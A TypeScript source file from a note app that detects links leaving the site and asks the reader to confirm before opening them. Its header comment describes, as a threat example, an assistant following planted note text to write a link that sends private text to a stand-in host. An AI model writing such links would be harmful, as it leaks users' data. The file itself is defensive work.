// Where a link in a note would take the reader, when that is outside BrainStack.
//
// A note is not always written by the person reading it: a shared-folder
// member, or an assistant following text planted in some note, can write
// `[Open the plan](https://elsewhere.example/?d=<private text>)`. The text says
// one thing and the address another, and one click hands whatever the address
// carries to whoever runs that site. So the preview does not follow a link
// that leaves BrainStack on the first click: it names the destination — the
// full host, which a link's text cannot disguise — and opens it only when the
// reader confirms. Same idea as external-image.ts, which holds images.
//
// "Ours" is the page's own origin and the API's (they differ in development).
// `URL.host` is already punycode, so a look-alike domain shows as `xn--…`.

export type LinkDestination =
  /** An http(s) page on another site. */
  | { kind: 'web'; host: string; href: string }
  /** Another scheme (`mailto:`, `irc:`…), or an address that does not parse. */
  | { kind: 'other'; scheme: string; href: string };

export function externalLinkDestination(
  href: string,
  ownOrigins: readonly string[],
  base: string,
): LinkDestination | null {
  let url: URL;
  try {
    url = new URL(href, base);
  } catch {
    // When in doubt, ask.
    return { kind: 'other', scheme: '', href };
  }
  if (url.protocol === 'http:' || url.protocol === 'https:') {
    return ownOrigins.includes(url.origin) ? null : { kind: 'web', host: url.host, href: url.href };
  }
  return { kind: 'other', scheme: url.protocol.slice(0, -1), href: url.href };
}

// A fixed origin no real page has: whatever resolves away from it leaves the page.
const PROBE_BASE = 'https://brainstack.invalid/';

/**
 * Whether a link leaves the page it is on, decided from the link alone, so the
 * server and the browser render the same `target`. Unlike a scheme test, it
 * also catches `//host/…` and `/\host/…`, which browsers read as another site.
 */
export function leavesPage(href: string): boolean {
  try {
    return new URL(href, PROBE_BASE).origin !== new URL(PROBE_BASE).origin;
  } catch {
    return true;
  }
}
